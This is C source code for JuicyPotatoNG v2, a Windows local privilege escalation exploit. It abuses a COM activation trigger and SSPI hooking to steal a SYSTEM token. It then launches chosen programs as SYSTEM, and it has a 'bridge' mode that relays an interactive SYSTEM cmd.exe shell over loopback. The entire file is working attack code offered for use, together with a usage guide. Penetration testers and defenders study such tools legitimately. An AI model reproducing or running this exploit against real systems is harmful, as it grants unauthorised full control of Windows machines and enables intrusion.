#include "Windows.h"
#include "stdio.h"
#include "stdlib.h"
#include "strsafe.h"
#include "PotatoTrigger.h"
#include "SSPIHooks.h"
#include "Bridge.h"

HANDLE g_hEventTokenStolen;
HANDLE g_hEventAuthTriggered;
HANDLE g_hTokenStolenPrimary;
HANDLE g_hTokenStolenSecondary;
BOOL g_systemTokenStolen;
BOOL g_InteractiveConsole = FALSE;

void usage();
void ImpersonateInteractiveSid();
BOOL EnablePriv(HANDLE hToken, LPCTSTR priv);
int Juicy(wchar_t* processtype, wchar_t* appname, wchar_t* cmdline);
int JuicyBridge(wchar_t* processtype, wchar_t* appname, wchar_t* cmdline);
#include <winternl.h>
typedef NTSTATUS(WINAPI* RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);

BOOL IsWindows2025(void) {
	HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
	RtlGetVersionPtr fn = (RtlGetVersionPtr)GetProcAddress(hNtdll, "RtlGetVersion");
	if (!fn) return FALSE;

	RTL_OSVERSIONINFOW vi = { sizeof(vi) };
	fn(&vi);

	// Windows Server 2025 / Windows 11 24H2 = 10.0.26100
	return (vi.dwMajorVersion == 10 &&
		vi.dwMinorVersion == 0 &&
		vi.dwBuildNumber >= 26100);
}
int wmain(int argc, wchar_t** argv)
{
	/* Bridge child fast path. The parent launches this same binary as
	   "<self> --bridge <port> "<program>" "<args>"" under the stolen SYSTEM
	   token; the child only performs the loopback relay and must run before
	   any exploit logic. */
	{
		int k, bi = -1;
		for (k = 1; k < argc; k++) {
			if (wcscmp(argv[k], L"--bridge") == 0) { bi = k; break; }
		}
		if (bi >= 0) {
			g_BridgeMode = TRUE;
			if (bi + 1 < argc) g_BridgePort = _wtoi(argv[bi + 1]);
			if (bi + 2 < argc) StringCchCopyW(g_BridgeProgram, 1024, argv[bi + 2]);
			if (bi + 3 < argc) StringCchCopyW(g_BridgeArgs, 2048, argv[bi + 3]);
			if (g_BridgePort < 1 || g_BridgePort > 65535)
				return 1;
			BridgeRunClient();
			return 0;
		}
	}

	printf("\n\n\t JuicyPotatoNG v2\n");
	printf("\t by decoder_it & splinter_code\n\n");
	WCHAR* defaultClsidStr;

	if (IsWindows2025())
	{
		defaultClsidStr = (WCHAR*)L"{A9819296-E5B3-4E67-8226-5E72CE9E1FB7}";

	}
	else
		defaultClsidStr = (WCHAR*)L"{854A20FB-2D44-457D-992F-EF13785D2B51}"; // Print Notify Service CLSID
	//WCHAR defaultClsidStr[] = L"{854A20FB-2D44-457D-992F-EF13785D2B51}"; // Print Notify Service CLSID
	WCHAR defaultComPort[] = L"10247";
	PWCHAR clsidStr = defaultClsidStr;
	PWCHAR comPort = defaultComPort;
	PWCHAR appname = NULL;
	PWCHAR cmdline = NULL;
	PWCHAR processtype = NULL;

	int cnt = 1;
	while ((argc > 1) && (argv[cnt][0] == '-'))
	{
		switch (argv[cnt][1])
		{

		case 't':
			++cnt;
			--argc;
			processtype = argv[cnt];
			break;

		case 'p':
			++cnt;
			--argc;
			appname = argv[cnt];
			break;

		case 'a':
			++cnt;
			--argc;
			cmdline = argv[cnt];
			break;

		case 'c':
			++cnt;
			--argc;
			clsidStr = argv[cnt];
			break;

		case 'l':
			++cnt;
			--argc;
			comPort = argv[cnt];
			break;

		case 'i':
			g_InteractiveConsole = TRUE;
			break;

		case 'w':
			g_UseBridge = TRUE;
			break;

		case 'P':
			++cnt;
			--argc;
			g_BridgePort = _wtoi(argv[cnt]);
			break;

		case '-':
			if (wcscmp(argv[cnt], L"--port") == 0) {
				++cnt;
				--argc;
				g_BridgePort = _wtoi(argv[cnt]);
			}
			else if (wcscmp(argv[cnt], L"--help") == 0) {
				usage();
				exit(0);
			}
			else {
				printf("Wrong Argument: %S\n", argv[cnt]);
				usage();
				exit(-1);
			}
			break;

		case 'h':
			usage();
			exit(0);

		default:
			printf("Wrong Argument: %S\n", argv[cnt]);
			usage();
			exit(-1);
		}
		++cnt;
		--argc;
	}

	if (g_UseBridge) {
		// Bridge mode can default both: try CreateProcessWithTokenW first
		// (only needs SeImpersonate) and run cmd.exe when -p is omitted.
		if (processtype == NULL) processtype = (PWCHAR)L"*";
		if (appname == NULL) appname = (PWCHAR)L"cmd.exe";
	}
	if (processtype == NULL || appname == NULL)
	{
		usage();
		exit(-1);
	}
	// -i is documented as valid only with CreateProcessAsUser.
	if (g_InteractiveConsole && *processtype == L't') {
		printf("[!] -i (interactive console) is only valid with CreateProcessAsUser; ignoring.\n");
		g_InteractiveConsole = FALSE;
	}
	if (g_BridgePort < 1 || g_BridgePort > 65535) {
		printf("[-] Invalid bridge port: %d (use 1-65535).\n", g_BridgePort);
		exit(1);
	}

	printf("[*] Testing CLSID %S - COM server port %S \n", clsidStr, comPort);
	g_hEventAuthTriggered = CreateEvent(NULL, TRUE, FALSE, NULL);
	g_hEventTokenStolen = CreateEvent(NULL, TRUE, FALSE, NULL);
	g_systemTokenStolen = FALSE;
	HookSSPIForTokenStealing(clsidStr);
	ImpersonateInteractiveSid();
	PotatoTrigger(clsidStr, comPort, g_hEventAuthTriggered);
	RevertToSelf();
	if (WaitForSingleObject(g_hEventAuthTriggered, 3000) == WAIT_TIMEOUT) {
		printf("[-] The privileged process failed to communicate with our COM Server :( Try a different COM port in the -l flag. \n");
	}
	else {
		if (WaitForSingleObject(g_hEventTokenStolen, 3000) == WAIT_TIMEOUT && g_systemTokenStolen) {
			printf("[-] Cannot capture a valid SYSTEM token, exiting... \n");
		}
		else {
			int ok = 0;
			if (g_systemTokenStolen)
				ok = g_UseBridge ? JuicyBridge(processtype, appname, cmdline)
					: Juicy(processtype, appname, cmdline);
			if (ok)
				printf("[+] Exploit successful! \n");
			else
				printf("[-] Exploit failed! \n");
		}
	}
	CloseHandle(g_hEventAuthTriggered);
	CloseHandle(g_hEventTokenStolen);
	CloseHandle(g_hTokenStolenPrimary);
	CloseHandle(g_hTokenStolenSecondary);
	return 0;
}

void ImpersonateInteractiveSid() {
	HANDLE hToken;
	if (!LogonUser(L"JuicyPotatoNG", L".", L"JuicyPotatoNG", LOGON32_LOGON_NEW_CREDENTIALS, LOGON32_PROVIDER_WINNT50, &hToken)) {
		printf("[!] LogonUser failed with error code %d \n", GetLastError());
		exit(-1);
	}
	ImpersonateLoggedOnUser(hToken);
}

BOOL EnablePriv(HANDLE hToken, LPCTSTR priv)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	PRIVILEGE_SET privs;
	BOOL privEnabled;
	if (!LookupPrivilegeValue(NULL, priv, &luid))
	{
		printf("LookupPrivilegeValue() failed, error %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), (PTOKEN_PRIVILEGES)NULL, (PDWORD)NULL))
	{
		printf("AdjustTokenPrivileges() failed, error %u\n", GetLastError());
		return FALSE;
	}
	privs.PrivilegeCount = 1;
	privs.Control = PRIVILEGE_SET_ALL_NECESSARY;
	privs.Privilege[0].Luid = luid;
	privs.Privilege[0].Attributes = SE_PRIVILEGE_ENABLED;
	if (!PrivilegeCheck(hToken, &privs, &privEnabled)) {
		printf("PrivilegeCheck() failed, error %u\n", GetLastError());
		return FALSE;
	}
	if (!privEnabled)
		return FALSE;
	return TRUE;
}

/* Launch a process with the stolen SYSTEM token through the selected creation
   call. When bridgeChild is TRUE the child is spawned hidden and console-less
   (so it can connect back over loopback); otherwise the legacy interactive
   desktop behaviour is preserved. Returns 1 on success, 0 on failure. */
static int LaunchTokenProcess(wchar_t* processtype, wchar_t* appname,
	wchar_t* command, BOOL bridgeChild)
{
	BOOL result = FALSE, isImpersonating = FALSE;
	PROCESS_INFORMATION pi;
	STARTUPINFO si;
	HANDLE hTokenCurrProc;
	DWORD creationFlags = bridgeChild ? CREATE_NO_WINDOW : 0;
	wchar_t desktopName[] = L"Winsta0\\default";

	// This exploit works when you have either SeImpersonate or SeAssignPrimaryToken privileges
	// We perform some token adjustments to succeed in both cases
	OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &hTokenCurrProc);
	if (EnablePriv(hTokenCurrProc, SE_IMPERSONATE_NAME)) {
		EnablePriv(g_hTokenStolenSecondary, SE_IMPERSONATE_NAME);
		EnablePriv(g_hTokenStolenSecondary, SE_ASSIGNPRIMARYTOKEN_NAME);
		ImpersonateLoggedOnUser(g_hTokenStolenSecondary);
		isImpersonating = TRUE;
	}
	else {
		if (!EnablePriv(hTokenCurrProc, SE_ASSIGNPRIMARYTOKEN_NAME)) {
			printf("[!] Current process doesn't have SeImpersonate or SeAssignPrimaryToken privileges, exiting... \n");
			exit(-1);
		}
	}
	CloseHandle(hTokenCurrProc);

	if (*processtype == L't' || *processtype == L'*')
	{
		ZeroMemory(&si, sizeof(STARTUPINFO));
		ZeroMemory(&pi, sizeof(PROCESS_INFORMATION));
		si.cb = sizeof(STARTUPINFO);
		// A bridge child must not be tied to a visible desktop.
		if (!bridgeChild) si.lpDesktop = desktopName;
		result = CreateProcessWithTokenW(g_hTokenStolenPrimary, 0, appname, command, creationFlags, NULL, NULL, &si, &pi);
		if (!result)
			printf("[-] CreateProcessWithTokenW Failed to create proc: %d\n", GetLastError());
		else
		{
			printf("[+] CreateProcessWithTokenW OK\n");
			CloseHandle(pi.hThread);
			CloseHandle(pi.hProcess);
			if (isImpersonating) RevertToSelf();
			return 1;
		}
	}
	if (*processtype == L'u' || *processtype == L'*')
	{
		ZeroMemory(&si, sizeof(STARTUPINFO));
		ZeroMemory(&pi, sizeof(PROCESS_INFORMATION));
		si.cb = sizeof(STARTUPINFO);
		// -i: launch on the interactive desktop and stay attached. This is the
		// documented "-i interactive console" behaviour and only applies to the
		// CreateProcessAsUser path.
		if (!bridgeChild && g_InteractiveConsole) si.lpDesktop = desktopName;
		result = CreateProcessAsUserW(g_hTokenStolenPrimary, appname, command, NULL, NULL, FALSE, creationFlags, NULL, L"\\", &si, &pi);
		if (!result)
			printf("[-] CreateProcessAsUser Failed to create proc: %d\n", GetLastError());
		else {
			printf("[+] CreateProcessAsUser OK\n");
			// Keep the console attached only for an interactive (-i) launch.
			if (!bridgeChild && g_InteractiveConsole) WaitForSingleObject(pi.hProcess, INFINITE);
			CloseHandle(pi.hThread);
			CloseHandle(pi.hProcess);
			if (isImpersonating) RevertToSelf();
			return 1;
		}
	}
	if (isImpersonating) RevertToSelf();
	return 0;
}

int Juicy(wchar_t* processtype, wchar_t* appname, wchar_t* cmdline) {
	wchar_t* command = NULL;
	DWORD maxCmdlineLen = 30000;
	int ret;

	if (cmdline != NULL)
	{
		command = (wchar_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, maxCmdlineLen * sizeof(WCHAR));
		if (command == NULL)
			return 0;
		StringCchCopyW(command, maxCmdlineLen, appname);
		StringCchCatW(command, maxCmdlineLen, L" ");
		StringCchCatW(command, maxCmdlineLen, cmdline);
	}

	ret = LaunchTokenProcess(processtype, appname, command, FALSE);
	if (command != NULL) HeapFree(GetProcessHeap(), 0, command);
	return ret;
}

/* Bridge mode: arm a 127.0.0.1 listener, then launch "<self> --bridge ..." with
   the stolen SYSTEM token. The child connects back and relays the chosen
   program into this console, giving an interactive SYSTEM shell without a
   usable desktop and without needing SeAssignPrimaryToken. */
int JuicyBridge(wchar_t* processtype, wchar_t* appname, wchar_t* cmdline) {
	wchar_t self[MAX_PATH];
	wchar_t* childArgs = NULL;
	wchar_t* childCmd = NULL;
	const DWORD maxArgs = 8192;
	const DWORD maxCmd = MAX_PATH + 8192 + 8;
	const wchar_t* prog = (appname && appname[0]) ? appname : L"cmd.exe";
	int ret = 0;

	if (GetModuleFileNameW(NULL, self, MAX_PATH) == 0) {
		printf("[-] GetModuleFileName failed (%lu).\n", GetLastError());
		return 0;
	}

	childArgs = (wchar_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, maxArgs * sizeof(WCHAR));
	childCmd = (wchar_t*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, maxCmd * sizeof(WCHAR));
	if (childArgs == NULL || childCmd == NULL) {
		printf("[-] Out of memory building the bridge command line.\n");
		goto cleanup;
	}

	// Arguments forwarded to the child: --bridge <port> "<program>" "<args>"
	StringCchPrintfW(childArgs, maxArgs, L"--bridge %d \"%ls\" \"%ls\"",
		g_BridgePort, prog, (cmdline && cmdline[0]) ? cmdline : L"");
	// Full command line used to launch the child (self is quoted for spaces).
	StringCchPrintfW(childCmd, maxCmd, L"\"%ls\" %ls", self, childArgs);

	if (!BridgeStartListener(g_BridgePort)) {
		printf("[-] Could not start the loopback listener on 127.0.0.1:%d.\n", g_BridgePort);
		goto cleanup;
	}

	printf("[*] Launching bridge payload as SYSTEM (program: %ls) ...\n", prog);
	if (!LaunchTokenProcess(processtype, self, childCmd, TRUE)) {
		printf("[-] Could not launch the bridge payload.\n");
		BridgeStopListener();
		goto cleanup;
	}

	printf("[*] Waiting for the SYSTEM shell on 127.0.0.1:%d ...\n", g_BridgePort);
	printf("    Type commands here; type 'exit' inside the shell to end.\n");
	fflush(stdout);
	BridgeWaitForShell();
	ret = 1;

cleanup:
	if (childArgs != NULL) HeapFree(GetProcessHeap(), 0, childArgs);
	if (childCmd != NULL) HeapFree(GetProcessHeap(), 0, childCmd);
	return ret;
}

void usage()
{
	printf("\n");

	printf("Mandatory args: \n"
		"-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both\n"
		"-p <program>: program to launch\n"
	);

	printf("\n\n");
	printf("Optional args: \n"
		"-l <port>: COM server listen port (Default 10247)\n"
		"-a <argument>: command line argument to pass to program (default NULL)\n"
		"-c <CLSID> (Default {854A20FB-2D44-457D-992F-EF13785D2B51})\n"
		"-i : interactive console (valid only with CreateProcessAsUser, i.e. -t u)\n"
	);

	printf("\n\n");
	printf("Bridge mode (interactive SYSTEM shell over loopback): \n"
		"-w : enable the loopback bridge (default cmd.exe; -p overrides)\n"
		"-P <port>, --port <port> : bridge listener port (Default 4444)\n"
		"    With -w, -t defaults to * (CreateProcessWithTokenW first) and\n"
		"    -p defaults to cmd.exe. Loopback only (127.0.0.1).\n"
		"    --bridge is internal and used by the child; do not pass it manually.\n"
	);

}